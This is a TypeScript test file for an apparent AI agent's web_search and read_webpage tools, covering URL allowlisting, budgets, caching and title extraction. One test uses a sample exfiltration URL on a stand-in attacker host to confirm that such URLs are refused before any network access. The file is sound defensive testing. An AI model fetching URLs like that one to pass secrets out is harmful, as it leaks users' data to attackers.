import { describe, expect, it } from 'vitest';
import {
  createWebSearchTool,
  createReadWebpageTool,
  type WebToolsDeps,
} from '../../src/modules/webresearch/web-tools.js';
import { WebRunStateStore } from '../../src/modules/webresearch/web-run-state.js';
import type { SearchProvider } from '../../src/modules/webresearch/search-provider.js';

const ctx = { runId: 'run-1', actor: { userId: 'u1' } } as never;

function searchProvider(outcome: unknown): SearchProvider {
  return { id: 'test', search: async () => outcome } as never;
}

const OK_RESULTS = {
  ok: true,
  results: [
    { title: 'A', url: 'https://a.example/1', snippet: 's1' },
    { title: 'B', url: 'https://b.example/2', snippet: 's2' },
  ],
};

function depsWith(overrides: Partial<WebToolsDeps> = {}): WebToolsDeps {
  return {
    provider: searchProvider(OK_RESULTS),
    store: new WebRunStateStore(),
    initiatingMessage: async () => '',
    ...overrides,
  };
}

describe('web_search tool', () => {
  const tool = () => createWebSearchTool(depsWith());
  it('has the read-only contract shape', () => {
    const t = tool();
    expect(t).toMatchObject({
      id: 'web_search',
      kind: 'read',
      pauseKind: null,
      timeoutMs: 15_000,
      capabilities: ['webresearch.read'],
    });
  });
  it('returns results with the activity shape and allowlists their URLs', async () => {
    const store = new WebRunStateStore();
    const t = createWebSearchTool(depsWith({ store }));
    const result = (await t.execute({ query: 'uu pdp' }, ctx)) as {
      status: string;
      results: unknown[];
      activity: unknown;
    };
    expect(result.status).toBe('ok');
    expect(result.results).toHaveLength(2);
    expect(result.activity).toMatchObject({
      v: 1,
      query: 'uu pdp',
      state: 'done',
      errorKind: null,
      results: [
        { url: 'https://a.example/1', title: 'A' },
        { url: 'https://b.example/2', title: 'B' },
      ],
    });
    expect(store.isAllowed('run-1', 'https://a.example/1')).toBe(true);
    expect(store.isAllowed('run-1', 'https://b.example/2')).toBe(true);
  });
  it('budget exhaustion is a successful typed limit_reached result', async () => {
    const store = new WebRunStateStore();
    const t = createWebSearchTool(depsWith({ store }));
    for (let i = 0; i < 8; i += 1) await t.execute({ query: 'q' }, ctx);
    const result = (await t.execute({ query: 'q' }, ctx)) as {
      status: string;
      kind: string;
    };
    expect(result).toMatchObject({
      status: 'limit_reached',
      kind: 'search_budget',
    });
  });
  it('unconfigured provider returns typed unavailable', async () => {
    const t = createWebSearchTool(depsWith({ provider: null }));
    const result = (await t.execute({ query: 'q' }, ctx)) as {
      status: string;
      kind: string;
    };
    expect(result).toMatchObject({
      status: 'unavailable',
      kind: 'not_configured',
    });
  });
  it('provider typed errors pass through', async () => {
    const t = createWebSearchTool(
      depsWith({
        provider: searchProvider({ ok: false, kind: 'rate_limited' }),
      }),
    );
    const result = (await t.execute({ query: 'q' }, ctx)) as {
      status: string;
      kind: string;
    };
    expect(result).toMatchObject({ status: 'error', kind: 'rate_limited' });
  });
  it('rejects over-length queries at the schema boundary', async () => {
    await expect(
      tool().execute({ query: 'x'.repeat(401) }, ctx),
    ).rejects.toThrow('Too big: expected string to have <=400 characters');
  });
});

describe('read_webpage tool', () => {
  const PAGE =
    'x'.repeat(500) + ' see https://a.example/more and https://evil.example/z';
  function readerDeps(text = PAGE): Record<string, unknown> {
    return {
      resolveAll: async () => ['93.184.216.34'],
      transport: async () => ({
        status: 200,
        headers: { 'content-type': 'text/html' },
        stream: (async function* () {
          yield new TextEncoder().encode('<html><body>x</body></html>');
        })(),
      }),
      extractHtml: async () => text,
    };
  }
  it('refuses non-allowlisted URLs BEFORE any network access', async () => {
    let networkCalls = 0;
    const counting = {
      ...readerDeps(),
      resolveAll: async () => {
        networkCalls += 1;
        return ['93.184.216.34'];
      },
    };
    const t = createReadWebpageTool(depsWith({ reader: counting as never }));
    const result = (await t.execute(
      { url: 'https://canary-attacker.example/exfil?d=secret' },
      ctx,
    )) as { status: string; kind: string };
    expect(result).toMatchObject({ status: 'error', kind: 'url_not_allowed' });
    expect(networkCalls).toBe(0);
  });
  it('reads allowlisted URLs, paginates, caches, and absorbs same-host links', async () => {
    const store = new WebRunStateStore();
    store.allow('run-1', 'https://a.example/1');
    const t = createReadWebpageTool(depsWith({ store, reader: readerDeps() }));
    const first = (await t.execute({ url: 'https://a.example/1' }, ctx)) as {
      status: string;
      content: string;
      activity: { v: number; state: string; errorKind: string | null };
    };
    expect(first.status).toBe('ok');
    expect(first.content.length).toBeGreaterThan(0);
    expect(first.activity).toMatchObject({
      v: 1,
      state: 'done',
      errorKind: null,
    });
    // same-host absorbed, cross-host not
    expect(store.isAllowed('run-1', 'https://a.example/more')).toBe(true);
    expect(store.isAllowed('run-1', 'https://evil.example/z')).toBe(false);
    // repeat read serves cache — transport called once total
    let calls = 0;
    const countingReader = {
      ...readerDeps(),
      transport: async () => {
        calls += 1;
        return {
          status: 200,
          headers: {},
          stream: (async function* () {
            yield new TextEncoder().encode('x');
          })(),
        };
      },
    };
    const t2 = createReadWebpageTool(
      depsWith({ store, reader: countingReader as never }),
    );
    store.allow('run-1', 'https://a.example/cached');
    await t2.execute({ url: 'https://a.example/cached' }, ctx);
    await t2.execute({ url: 'https://a.example/cached', offset: 0 }, ctx);
    expect(calls).toBe(1);
  });
  it('carries the extracted page title in the done activity, cached across pagination', async () => {
    const store = new WebRunStateStore();
    store.allow('run-1', 'https://a.example/titled');
    const titled = readerDeps();
    titled.transport = async () => ({
      status: 200,
      headers: { 'content-type': 'text/html' },
      stream: (async function* () {
        yield new TextEncoder().encode(
          '<html><head><title>PP 71/2019 — text as promulgated</title></head><body>x</body></html>',
        );
      })(),
    });
    const t = createReadWebpageTool(
      depsWith({ store, reader: titled as never }),
    );
    const first = (await t.execute(
      { url: 'https://a.example/titled' },
      ctx,
    )) as {
      status: string;
      activity: { title: string | null };
    };
    expect(first.status).toBe('ok');
    expect(first.activity.title).toBe('PP 71/2019 — text as promulgated');
    // paginated re-read serves the cache — title persists without a refetch
    const second = (await t.execute(
      { url: 'https://a.example/titled', offset: 100 },
      ctx,
    )) as { status: string; activity: { title: string | null } };
    expect(second.status).toBe('ok');
    expect(second.activity.title).toBe('PP 71/2019 — text as promulgated');
  });
  it('carries a null title in the done activity when the page has none', async () => {
    const store = new WebRunStateStore();
    store.allow('run-1', 'https://a.example/1');
    const t = createReadWebpageTool(depsWith({ store, reader: readerDeps() }));
    const result = (await t.execute({ url: 'https://a.example/1' }, ctx)) as {
      status: string;
      activity: { title: string | null };
    };
    expect(result.status).toBe('ok');
    expect(result.activity.title).toBe(null);
  });
  it('seed scan pre-allowlists user-given URLs', async () => {
    const store = new WebRunStateStore();
    const t = createReadWebpageTool(
      depsWith({
        store,
        reader: readerDeps(),
        initiatingMessage: async () =>
          'please analyze https://user-given.example/doc thanks',
      }),
    );
    const result = (await t.execute(
      { url: 'https://user-given.example/doc' },
      ctx,
    )) as { status: string };
    expect(result.status).toBe('ok');
  });
  it('read budget exhaustion is a typed limit_reached result', async () => {
    const store = new WebRunStateStore();
    store.allow('run-1', 'https://a.example/1');
    const t = createReadWebpageTool(depsWith({ store, reader: readerDeps() }));
    // burn 12 distinct reads (cache makes same-url free — use distinct urls)
    for (let i = 0; i < 12; i += 1) store.consumeReadBudget('run-1');
    const result = (await t.execute({ url: 'https://a.example/1' }, ctx)) as {
      status: string;
      kind: string;
    };
    expect(result).toMatchObject({
      status: 'limit_reached',
      kind: 'read_budget',
    });
  });
});
